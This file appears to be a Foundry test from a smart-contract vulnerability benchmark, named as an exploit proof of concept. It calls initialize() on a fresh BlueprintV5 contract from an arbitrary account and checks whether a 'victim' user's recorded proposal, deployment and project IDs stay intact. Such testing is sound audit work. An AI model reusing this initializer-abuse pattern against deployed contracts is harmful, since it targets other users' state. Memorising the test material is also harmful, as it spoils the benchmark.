// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9018_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        BlueprintV5 fresh = new BlueprintV5();
        address victim = address(0xBEEF);
        bytes32 pid1 = keccak256("proposal-project");
        bytes32 pid2 = keccak256("deployment-project");

        vm.startPrank(victim);
        bytes32 reqProp = fresh.createProjectIDAndProposalRequest(pid1, "recParam", "serverURL");
        bytes32 reqDep = fresh.createProjectIDAndDeploymentRequest(pid2, "proposal", "serverURL");
        vm.stopPrank();

        bytes32 beforeProp = fresh.getLatestProposalRequestID(victim);
        bytes32 beforeDep = fresh.getLatestDeploymentRequestID(victim);
        bytes32 beforeProj = fresh.getLatestUserProjectID(victim);

        assertEq(beforeProp, reqProp, "proposal request not recorded");
        assertEq(beforeDep, reqDep, "deployment request not recorded");
        assertTrue(beforeProj != bytes32(0), "project ID not recorded");

        fresh.initialize();

        assertEq(fresh.getLatestProposalRequestID(victim), beforeProp, "latestProposalRequestID corrupted by initialize");
        assertEq(fresh.getLatestDeploymentRequestID(victim), beforeDep, "latestDeploymentRequestID corrupted by initialize");
        assertEq(fresh.getLatestUserProjectID(victim), beforeProj, "latestProjectID corrupted by initialize");
    }
}
